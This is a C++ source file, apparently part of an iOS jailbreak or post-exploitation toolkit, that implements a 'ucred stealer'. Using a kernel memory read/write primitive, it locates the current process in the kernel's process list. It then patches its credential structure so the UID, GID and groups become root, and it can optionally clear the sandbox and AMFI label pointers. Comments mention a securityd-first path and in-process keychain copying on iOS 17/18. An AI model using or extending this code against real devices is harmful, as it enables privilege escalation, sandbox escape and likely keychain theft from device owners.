// KernelUcredStealer.cpp - 内核 ucred 窃取实现
// 基于 libjailbreak (Dopamine) 的 proc_find + ucred patch 逻辑
// 参考: https://github.com/opa334/Dopamine/tree/master/BaseBin/libjailbreak
#include "permissions/KernelUcredStealer.h"
#include "kernel/KernelStructAccessor.h"
#include "kernel/VersionSupport.h"
#include <string.h>
#include <stdio.h>
#include <unistd.h>

namespace permissions {

// iOS 17/18 行为分支（样本 libuiopsersvc: :2204 / :2186 / :2206）
const char* KernelUcredStealer::PreferredPathForVersion(const char* ios_version) {
    kernel::versionsupport::IOSBehavior b =
        kernel::versionsupport::BehaviorForVersion(ios_version);
    if (b.minimal_helper_only) return "ios18-minimal-helper-only";   // :2206
    if (b.securityd_first) return "securityd-first";                 // :2204
    return "legacy";                                                 // 15/16 及以下
}

const char* KernelUcredStealer::PreferredPathForCurrentDevice() {
    return PreferredPathForVersion(kernel::versionsupport::CurrentVersionString());
}

// 第 15 轮：iOS 17/18 securityd-first 拷贝路径阶段判定
//   能走到 ucred patch → 内核读写已建立 → exploit_ready=true；其余状态取保守默认值
SecuritydCopyPlan KernelUcredStealer::CopyPlanForVersion(const char* ios_version) {
    SecuritydCopyState st;
    st.exploit_ready = true;
    return PlanForVersion(st, ios_version);
}

KernelUcredStealer::KernelUcredStealer()
    : orig_uid_(0), orig_ruid_(0), orig_svuid_(0), orig_gid_(0),
      orig_label_sandbox_(0), orig_label_amfi_(0), label_backed_(false),
      use_accessor_(true), patch_label_(false) {
    memset(orig_groups_, 0, sizeof(orig_groups_));
}

KernelUcredStealer::~KernelUcredStealer() {
}

uint64_t KernelUcredStealer::FindCurrentProc(kernel::IKernelMemory* km,
                                              kernel::IOffsetProvider* offsets) {
    if (!km || !offsets) return 0;

    // 方法1: 通过 allproc 全局变量遍历进程链表
    // allproc 地址需要从内核符号表获取 (运行时确定)
    uint64_t allproc = offsets->Allproc();
    if (allproc == 0) {
        // 方法2: 通过 task 端口获取当前进程的 proc
        // 这需要内核 task 端口 (tfp0) 和 task_self
        // 简化实现: 返回 0 表示需要外部传入
        return 0;
    }

    pid_t my_pid = getpid();

    // 第 21 轮：默认经 kernel::KernelStructAccessor（偏移 0 = 未解析 → 不发读请求）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        return acc.FindProcByPid(allproc, (uint32_t)my_pid, 10000);
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用，第 20 轮前原样保留）
    uint64_t proc = allproc;

    // 遍历 allproc 链表
    for (int i = 0; i < 10000 && proc != 0; i++) {
        uint32_t pid = km->Read<uint32_t>(proc + offsets->ProcPid());
        if (pid == (uint32_t)my_pid) {
            return proc;
        }
        proc = km->Read<uint64_t>(proc + offsets->ProcListNext());
        if (proc == allproc) break;  // 循环回到起点
    }

    return 0;
}

void KernelUcredStealer::Steal(kernel::IKernelMemory* km,
                                kernel::IOffsetProvider* offsets) {
    if (!km || !offsets) return;

    // 0. iOS 17/18 行为分支（样本 libuiopsersvc: :2204 / :2186 / :2206）
    kernel::versionsupport::IOSBehavior beh =
        kernel::versionsupport::BehaviorForVersion(kernel::versionsupport::CurrentVersionString());
    if (beh.securityd_first) {
        printf("[*] KernelUcredStealer: iOS 17+ securityd-first (skip RO2/setuid, "
               "cred snapshot path)\n");
    }
    if (!beh.allows_setuid) {
        printf("[*] KernelUcredStealer: no setuid on iOS 17+ — ucred in-place patch only\n");
    }
    if (beh.minimal_helper_only) {
        printf("[*] KernelUcredStealer: iOS 18 minimal helper-only "
               "(no in-process CopyKeychain)\n");
    }
    if (beh.ucred_zone_may_be_ro) {
        printf("[*] KernelUcredStealer: iOS 18 ucred zone may be RO "
               "(needs RORestrictedUcredPatcher-style write or securityd copy)\n");
    }
    printf("[*] KernelUcredStealer: path=%s\n", PreferredPathForCurrentDevice());

    // 0.5 iOS 17/18 securityd-first 拷贝路径阶段判定（第 15 轮，SecuritydFirstPath）
    //     证据: libuiopsersvc:2204 / :2206 / :2393 / :2399 / :2755 / :2774 / :2138
    {
        SecuritydCopyPlan plan =
            CopyPlanForVersion(kernel::versionsupport::CurrentVersionString());
        printf("[*] KernelUcredStealer: copy-phase=%s block=%s (evidence :%d)\n",
               PhaseName(plan.next), BlockName(plan.block), plan.evidence_line);
        printf("[*] KernelUcredStealer: copy-reason=%s\n", plan.reason);
    }

    // 1. 找到当前进程 proc_t
    uint64_t proc = FindCurrentProc(km, offsets);
    if (proc == 0) {
        printf("[-] KernelUcredStealer: cannot find current proc\n");
        return;
    }
    printf("[+] Found current proc at 0x%llx\n", proc);

    // 第 21 轮：偏移消费统一走 kernel::KernelStructAccessor（零偏移 = 未解析 → 不发读）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        if (acc.UsableFieldCount() == 0) {
            printf("[-] KernelUcredStealer: 0 of 19 offsets resolved — refusing 0-offset reads\n");
            return;
        }
        uint64_t proc_ro = 0;
        if (!acc.ProcProcRO(proc, &proc_ro) || proc_ro == 0) {
            printf("[-] Cannot read proc_ro\n");
            return;
        }
        uint64_t ucred = 0;
        if (!acc.ProcROUcred(proc_ro, &ucred) || ucred == 0) {
            printf("[-] Cannot read ucred\n");
            return;
        }
        printf("[+] ucred at 0x%llx\n", ucred);
        BackupUcred(km, ucred, offsets);
        PatchUID(km, ucred, offsets);
        PatchGroups(km, ucred, offsets);
        if (patch_label_) {   // 第 35 轮：开关开启才清 cr_label 两个 perpolicy 指针
            printf("[*] KernelUcredStealer: patch_label on — clearing cr_label perpolicy\n");
            PatchLabel(km, ucred, offsets, 0, 0);
        }
        printf("[+] ucred patched: process now has root privileges\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）

    // 2. 读取 proc_ro
    uint64_t proc_ro = km->Read<uint64_t>(proc + offsets->ProcProcRO());
    if (proc_ro == 0) {
        printf("[-] Cannot read proc_ro\n");
        return;
    }

    // 3. 读取 ucred
    uint64_t ucred = km->Read<uint64_t>(proc_ro + offsets->ProcROUcred());
    if (ucred == 0) {
        printf("[-] Cannot read ucred\n");
        return;
    }
    printf("[+] ucred at 0x%llx\n", ucred);

    // 4. 备份原始值
    BackupUcred(km, ucred, offsets);

    // 5. 修改 UID/GID 为 0 (root)
    PatchUID(km, ucred, offsets);

    // 6. 修改组列表
    PatchGroups(km, ucred, offsets);

    // 7. 第 35 轮：开关开启才清 cr_label 两个 perpolicy 指针
    if (patch_label_) {
        printf("[*] KernelUcredStealer: patch_label on — clearing cr_label perpolicy\n");
        PatchLabel(km, ucred, offsets, 0, 0);
    }

    printf("[+] ucred patched: process now has root privileges\n");
}

void KernelUcredStealer::BackupUcred(kernel::IKernelMemory* km, uint64_t ucred,
                                       kernel::IOffsetProvider* offsets) {
    // 第 21 轮：默认经 KernelStructAccessor（偏移 0 = 未解析 → 不读、保留 0 备份值）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        uint32_t v = 0;
        if (acc.UcredUID(ucred, &v)) orig_uid_ = v;
        if (acc.UcredRUID(ucred, &v)) orig_ruid_ = v;
        if (acc.UcredSVUID(ucred, &v)) orig_svuid_ = v;
        if (acc.UcredGID(ucred, &v)) orig_gid_ = v;
        printf("[+] Backed up ucred (accessor): uid=%d ruid=%d svuid=%d gid=%d\n",
               orig_uid_, orig_ruid_, orig_svuid_, orig_gid_);
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    // 使用 offsets 提供的偏移, 与 PatchUID 保持一致
    orig_uid_ = km->Read<uint32_t>(ucred + offsets->UcredUID());
    orig_ruid_ = km->Read<uint32_t>(ucred + offsets->UcredRUID());
    orig_svuid_ = km->Read<uint32_t>(ucred + offsets->UcredSVUID());
    orig_gid_ = km->Read<uint32_t>(ucred + offsets->UcredGID());

    printf("[+] Backed up ucred: uid=%d ruid=%d svuid=%d gid=%d\n",
           orig_uid_, orig_ruid_, orig_svuid_, orig_gid_);
}

void KernelUcredStealer::RestoreUcred(kernel::IKernelMemory* km, uint64_t ucred,
                                        kernel::IOffsetProvider* offsets) {
    // 第 21 轮：默认经 KernelStructAccessor
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        bool ok = true;
        ok = acc.SetUcredUID(ucred, orig_uid_) && ok;      // 第 23 轮：统一走 setter
        ok = acc.SetUcredRUID(ucred, orig_ruid_) && ok;
        ok = acc.SetUcredSVUID(ucred, orig_svuid_) && ok;
        ok = acc.SetUcredGID(ucred, orig_gid_) && ok;
        printf(ok ? "[+] ucred restored (accessor)\n"
                  : "[-] ucred restore incomplete (accessor: offset unresolved)\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    km->Write<uint32_t>(ucred + offsets->UcredUID(), orig_uid_);
    km->Write<uint32_t>(ucred + offsets->UcredRUID(), orig_ruid_);
    km->Write<uint32_t>(ucred + offsets->UcredSVUID(), orig_svuid_);
    km->Write<uint32_t>(ucred + offsets->UcredGID(), orig_gid_);
    printf("[+] ucred restored\n");
}

void KernelUcredStealer::PatchUID(kernel::IKernelMemory* km,
                                    uint64_t ucred,
                                    kernel::IOffsetProvider* offsets) {
    // 第 21 轮：默认经 KernelStructAccessor
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        bool ok = true;
        ok = acc.SetUcredUID(ucred, 0) && ok;   // cr_uid = 0
        ok = acc.SetUcredRUID(ucred, 0) && ok;  // 第 23 轮：cr_ruid = 0（原为 acc.WriteU32 + 外取 UcredRUID）
        ok = acc.SetUcredSVUID(ucred, 0) && ok; // 第 23 轮：cr_svuid = 0（原为 acc.WriteU32 + 外取 UcredSVUID）
        ok = acc.SetUcredGID(ucred, 0) && ok;   // cr_gid = 0
        printf(ok ? "[+] UID/GID patched to 0 (accessor)\n"
                  : "[-] UID/GID patch incomplete (accessor: offset unresolved)\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    // 写入 cr_uid = 0
    km->Write<uint32_t>(ucred + offsets->UcredUID(), 0);
    // 写入 cr_ruid = 0
    km->Write<uint32_t>(ucred + offsets->UcredRUID(), 0);
    // 写入 cr_svuid = 0
    km->Write<uint32_t>(ucred + offsets->UcredSVUID(), 0);
    // 写入 cr_gid = 0
    km->Write<uint32_t>(ucred + offsets->UcredGID(), 0);

    printf("[+] UID/GID patched to 0\n");
}

void KernelUcredStealer::PatchGroups(kernel::IKernelMemory* km,
                                       uint64_t ucred,
                                       kernel::IOffsetProvider* offsets) {
    // 修改组列表: 第一个组设为 0 (wheel)
    uint32_t groups[16] = {0};

    // 第 21 轮：默认经 KernelStructAccessor::SetUcredGroups（count 上限 16，偏移 0 → 不写）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        bool ok = acc.SetUcredGroups(ucred, groups, 16);
        printf(ok ? "[+] Groups patched (accessor)\n"
                  : "[-] Groups patch skipped (accessor: offset unresolved)\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    km->Write(ucred + offsets->UcredGroups(), groups, sizeof(groups));
    printf("[+] Groups patched\n");
}

// ---- 第 33 轮：cr_label 两个 perpolicy 指针（消费 SetLabelSandbox / SetLabelAMFI）----

void KernelUcredStealer::BackupLabel(kernel::IKernelMemory* km,
                                      uint64_t ucred,
                                      kernel::IOffsetProvider* offsets) {
    if (!km || !offsets) return;
    // 第 33 轮：默认经 KernelStructAccessor::UcredLabelSandbox / UcredLabelAMFI
    //   （偏移 0 = 未解析 → 不发读请求，label_backed_ 保持 false）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        uint64_t sbx = 0, amfi = 0;
        bool ok_s = acc.UcredLabelSandbox(ucred, &sbx);
        bool ok_a = acc.UcredLabelAMFI(ucred, &amfi);
        if (ok_s) orig_label_sandbox_ = sbx;
        if (ok_a) orig_label_amfi_ = amfi;
        label_backed_ = ok_s || ok_a;
        printf("[+] Backed up label (accessor): sandbox=0x%llx amfi=0x%llx%s\n",
               orig_label_sandbox_, orig_label_amfi_,
               label_backed_ ? "" : " (unresolved, nothing backed)");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    orig_label_sandbox_ = km->Read<uint64_t>(ucred + offsets->LabelSandbox());
    orig_label_amfi_ = km->Read<uint64_t>(ucred + offsets->LabelAMFI());
    label_backed_ = true;
    printf("[+] Backed up label: sandbox=0x%llx amfi=0x%llx\n",
           orig_label_sandbox_, orig_label_amfi_);
}

void KernelUcredStealer::PatchLabel(kernel::IKernelMemory* km,
                                     uint64_t ucred,
                                     kernel::IOffsetProvider* offsets,
                                     uint64_t sandbox_label, uint64_t amfi_label) {
    if (!km || !offsets) return;
    // 第 33 轮：默认经 KernelStructAccessor::SetLabelSandbox / SetLabelAMFI
    //   （偏移 0 → WriteU64 早退，不下发写请求）
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        bool ok = true;
        ok = acc.SetLabelSandbox(ucred, sandbox_label) && ok;
        ok = acc.SetLabelAMFI(ucred, amfi_label) && ok;
        printf(ok ? "[+] label patched (accessor): sandbox=0x%llx amfi=0x%llx\n"
                  : "[-] label patch incomplete (accessor: offset unresolved)\n",
               sandbox_label, amfi_label);
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    km->Write<uint64_t>(ucred + offsets->LabelSandbox(), sandbox_label);
    km->Write<uint64_t>(ucred + offsets->LabelAMFI(), amfi_label);
    printf("[+] label patched: sandbox=0x%llx amfi=0x%llx\n", sandbox_label, amfi_label);
}

void KernelUcredStealer::RestoreLabel(kernel::IKernelMemory* km,
                                       uint64_t ucred,
                                       kernel::IOffsetProvider* offsets) {
    if (!km || !offsets) return;
    if (!label_backed_) {
        printf("[-] RestoreLabel: no label backup, skipped\n");
        return;
    }
    // 第 33 轮：默认经 KernelStructAccessor::SetLabelSandbox / SetLabelAMFI
    if (use_accessor_) {
        kernel::KernelStructAccessor acc(km, offsets);
        bool ok = true;
        ok = acc.SetLabelSandbox(ucred, orig_label_sandbox_) && ok;
        ok = acc.SetLabelAMFI(ucred, orig_label_amfi_) && ok;
        printf(ok ? "[+] label restored (accessor)\n"
                  : "[-] label restore incomplete (accessor: offset unresolved)\n");
        return;
    }

    // 旧路径（SetUseAccessor(false) 时回滚使用）
    km->Write<uint64_t>(ucred + offsets->LabelSandbox(), orig_label_sandbox_);
    km->Write<uint64_t>(ucred + offsets->LabelAMFI(), orig_label_amfi_);
    printf("[+] label restored\n");
}

} // namespace permissions
